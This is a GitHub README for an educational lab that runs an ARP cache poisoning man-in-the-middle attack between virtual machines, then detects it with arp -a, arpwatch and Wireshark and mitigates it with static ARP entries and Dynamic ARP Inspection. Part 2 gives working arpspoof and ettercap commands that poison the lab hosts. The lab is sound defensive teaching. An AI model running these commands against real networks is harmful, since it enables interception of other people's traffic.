# 🛡️ ARP Spoofing Attack & Detection Lab

![Status](https://img.shields.io/badge/Status-Complete-success)
![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-557C94?logo=kalilinux&logoColor=white)
![Tool](https://img.shields.io/badge/Tool-Wireshark-1679A7?logo=wireshark&logoColor=white)
![Tool](https://img.shields.io/badge/Tool-Ettercap-red)
![Focus](https://img.shields.io/badge/Focus-Blue%20Team%20%7C%20Detection-blue)
![License](https://img.shields.io/badge/License-MIT-green)

> A hands-on lab demonstrating an **ARP spoofing (ARP cache poisoning) attack** in an isolated virtual environment, then **detecting and mitigating** it — covering both the offensive and defensive sides of a Layer 2 Man-in-the-Middle attack.

---

## ⚠️ Ethical Notice

> **This lab was performed entirely inside an isolated virtual network (VirtualBox Host-Only / Internal network) using virtual machines I own.**
> No real, production, university, or third-party network was involved at any stage.
> ARP spoofing against a network you do not own or are not authorized to test is **illegal** (in Sri Lanka, under the **Computer Crimes Act No. 24 of 2007**) and unethical. This project exists **solely for defensive education** — understanding the attack in order to detect and prevent it.

---

## 📋 Table of Contents
1. [Objective](#-objective)
2. [Background: Why ARP Is Vulnerable](#-background-why-arp-is-vulnerable)
3. [Lab Environment](#-lab-environment)
4. [Part 1 — Establish a Baseline (Normal ARP)](#-part-1--establish-a-baseline-normal-arp)
5. [Part 2 — Launch the ARP Spoofing Attack](#-part-2--launch-the-arp-spoofing-attack)
6. [Part 3 — Detect the Attack](#-part-3--detect-the-attack)
7. [Part 4 — Mitigation & Defense](#-part-4--mitigation--defense)
8. [Key Takeaways](#-key-takeaways)
9. [Skills Demonstrated](#-skills-demonstrated)

---

## 🎯 Objective

To demonstrate, in a controlled lab, how an attacker can poison the ARP caches of hosts on a local link to become a **Man-in-the-Middle (MITM)**, and — more importantly — how a defender can **detect** the poisoning and **mitigate** it.

**Learning goals:**
- Understand the ARP protocol and why it has no built-in authentication
- Observe ARP cache poisoning at the packet level in Wireshark
- Detect the attack using `arp -a`, `arpwatch`, and Wireshark's duplicate-address detection
- Apply mitigations: static ARP entries and Dynamic ARP Inspection (DAI)

---

## 🧠 Background: Why ARP Is Vulnerable

**ARP (Address Resolution Protocol)** maps a known **IP address** to a **MAC address** on the local link. When a host needs to send a frame but doesn't know the destination's MAC, it broadcasts an **ARP request** (`FF:FF:FF:FF:FF:FF`), and the owner of that IP replies with its MAC.

The flaw: **ARP has no authentication.** A host will:
- **Trust any ARP reply it receives** — even one it never requested (gratuitous ARP)
- **Overwrite** its existing cache entry with the **most recent** reply (last-write-wins)

An attacker abuses this by **flooding forged ARP replies** claiming *"the gateway's IP belongs to MY MAC."* Because the newest reply always wins and nothing is verified, the victim's cache is poisoned:

```
Legitimate:   192.168.56.1  →  gateway's real MAC
Poisoned:     192.168.56.1  →  ATTACKER's MAC      ← the lie
```

All gateway-bound traffic now flows **through the attacker** = Man-in-the-Middle (on-path) attack.

![description](images/01-arp-theory-diagram.png)
📸 **Screenshot:** `images/01-arp-theory-diagram.png` — *(diagram of normal ARP vs poisoned ARP; can be drawn in Packet Tracer or a diagram tool)*

---

## 🖥️ Lab Environment

| Role | OS | IP (Host-Only net) | Purpose |
|------|-----|-------------------|---------|
| **Attacker** | Kali Linux | 192.168.56.10 | Launches the ARP spoof |
| **Victim** | Ubuntu / Windows VM | 192.168.56.20 | Target whose cache is poisoned |
| **Gateway** | VirtualBox Host-Only adapter | 192.168.56.1 | The impersonated device |

> **Network mode:** VirtualBox **Host-Only Adapter** (or **Internal Network**) — fully isolated from the physical LAN and the internet. This guarantees the attack cannot escape the lab.
![description](images/02-lab-topology.png)
📸 **Screenshot:** `images/02-lab-topology.png` — *(VirtualBox network settings showing Host-Only mode)*
![description](images/03-vm-ip-config.png)
📸 **Screenshot:** `images/03-vm-ip-config.png` — *(`ip a` on attacker and victim showing their lab IPs)*

---

## 🟢 Part 1 — Establish a Baseline (Normal ARP)

Before attacking, record the **correct** state so we can prove the poisoning later.

**On the victim**, view the current ARP cache:
```bash
# Linux victim
ip neigh
# or
arp -a

# Windows victim
arp -a
```

Note the **real MAC address** mapped to the gateway (`192.168.56.1`). This is the "known good" value.

**On the attacker**, confirm you can see both hosts:
```bash
sudo arp-scan --localnet
```
![description](images/04-baseline-arp-victim.png)
📸 **Screenshot:** `images/04-baseline-arp-victim.png` — *(victim's ARP cache showing the REAL gateway MAC)*
![description](images/05-arp-scan-attacker.png)
📸 **Screenshot:** `images/05-arp-scan-attacker.png` — *(arp-scan output listing the gateway + victim)*

> 📝 **Record the gateway's true MAC here:** `__:__:__:__:__:__`

---

## 🔴 Part 2 — Launch the ARP Spoofing Attack

> Performed only inside the isolated lab. The goal is to **observe** the poisoning so we can detect it in Part 3.

**Enable IP forwarding** on the attacker (so traffic still flows and the victim doesn't lose connectivity — a stealthy MITM):
```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

**Option A — using `arpspoof` (dsniff):**
```bash
# Tell the victim that the gateway is us
sudo arpspoof -i eth0 -t 192.168.56.20 192.168.56.1

# (In a second terminal) Tell the gateway that the victim is us — full bidirectional MITM
sudo arpspoof -i eth0 -t 192.168.56.1 192.168.56.20
```

**Option B — using `ettercap` (GUI or text):**
```bash
sudo ettercap -T -i eth0 -M arp:remote /192.168.56.20// /192.168.56.1//
```
![description](images/06-attack-running.png)
📸 **Screenshot:** `images/06-attack-running.png` — *(arpspoof/ettercap actively sending forged replies)*

---

## 🔍 Part 3 — Detect the Attack

This is the **core of the lab** — the blue-team / defensive value.

### Detection Method 1 — Compare the ARP cache (`arp -a`)

**On the victim**, check the ARP cache again:
```bash
arp -a
```
Compare the gateway's MAC against the **baseline** from Part 1. If `192.168.56.1` now shows the **attacker's MAC** → **poisoned!**

🚩 **The tell-tale sign:** two different IPs (the gateway *and* the attacker) now map to the **same MAC address**, or the gateway's MAC has **changed** from the baseline.
![description](images/07-poisoned-arp-cache.png)
📸 **Screenshot:** `images/07-poisoned-arp-cache.png` — *(victim's ARP cache now showing the WRONG/attacker MAC for the gateway — side by side with the baseline)*

### Detection Method 2 — `arpwatch`

`arpwatch` monitors ARP activity and logs/alerts whenever an IP↔MAC pairing **changes**:
```bash
sudo apt install arpwatch
sudo arpwatch -i eth0
# Watch for "changed ethernet address" or "flip flop" messages in syslog:
sudo tail -f /var/log/syslog | grep arpwatch
```



### Detection Method 3 — Wireshark

Capture on the victim or attacker interface and filter for ARP:
```
arp
```
Wireshark flags poisoning automatically:
> **"duplicate use of <IP> detected!"** — shown when two different MACs claim the same IP.

Also look for a **flood of unsolicited ARP replies** (many `ARP reply` packets with no matching requests) — a classic spoofing fingerprint.
![description](images/09-wireshark-duplicate-ip.png)
📸 **Screenshot:** `images/09-wireshark-duplicate-ip.png` — *(Wireshark showing "duplicate use of IP detected" warning)*

---

## 🛡️ Part 4 — Mitigation & Defense

### 1. Static ARP entries (host-level)
Manually pin the gateway's MAC so forged replies are ignored:
```bash
# Linux
sudo arp -s 192.168.56.1 <REAL_GATEWAY_MAC>

# Windows (admin)
arp -s 192.168.56.1 <REAL-GATEWAY-MAC>
```
After this, re-run the attack — the cache should **no longer** be poisoned.
![description](images/11-static-arp-defense.png)
📸 **Screenshot:** `images/11-static-arp-defense.png` — *(static ARP entry set; attack no longer changes the cache)*

### 2. Dynamic ARP Inspection (DAI) — switch-level
On managed/enterprise switches, **DAI** validates every ARP packet against a trusted DHCP-snooping binding table and **drops** forged ones. *(Can be demonstrated conceptually in Packet Tracer with a managed switch.)*

### 3. Other defenses
- **DHCP snooping** (builds the trusted table DAI relies on)
- **Port security** (limits MACs per port)
- **Encryption** (HTTPS/TLS, VPN, SSH) — even if traffic is intercepted, it stays unreadable *(ties to my Telnet-vs-SSH lab)*



---

## 💡 Key Takeaways

- **ARP has no authentication** — hosts trust any reply and overwrite with the newest one (last-write-wins = a race condition the attacker wins by flooding).
- **The attack works only on the local link** — ARP broadcasts don't cross routers, so spoofing is confined to one segment.
- **Detection relies on spotting inconsistency** — an IP↔MAC mapping that *changes*, or two IPs sharing one MAC, is the fingerprint of poisoning.
- **Defense is layered** — static ARP (host), DAI + DHCP snooping (switch), and encryption (so intercepted data is useless).

---

## 🧰 Skills Demonstrated

`ARP Protocol` · `Man-in-the-Middle (On-Path) Attacks` · `Packet Analysis (Wireshark)` · `Kali Linux` · `Network Security` · `Threat Detection` · `Blue Team Defense` · `Virtualization (VirtualBox)`

---

## 📂 Repository Structure
```
arp-spoofing-detection-lab/
├── README.md
├── LICENSE
└── images/
    ├── 01-arp-theory-diagram.png
    ├── 02-lab-topology.png
    ├── 03-vm-ip-config.png
    ├── 04-baseline-arp-victim.png
    ├── 05-arp-scan-attacker.png
    ├── 06-attack-running.png
    ├── 07-poisoned-arp-cache.png
    ├── 08-arpwatch-alert.png
    ├── 09-wireshark-duplicate-ip.png
    ├── 10-wireshark-arp-flood.png
    ├── 11-static-arp-defense.png
    └── 12-dai-packet-tracer.png
```

---

*Lab completed by **Lowamina Pigera** · [GitHub: @lowamina](https://github.com/lowamina)*
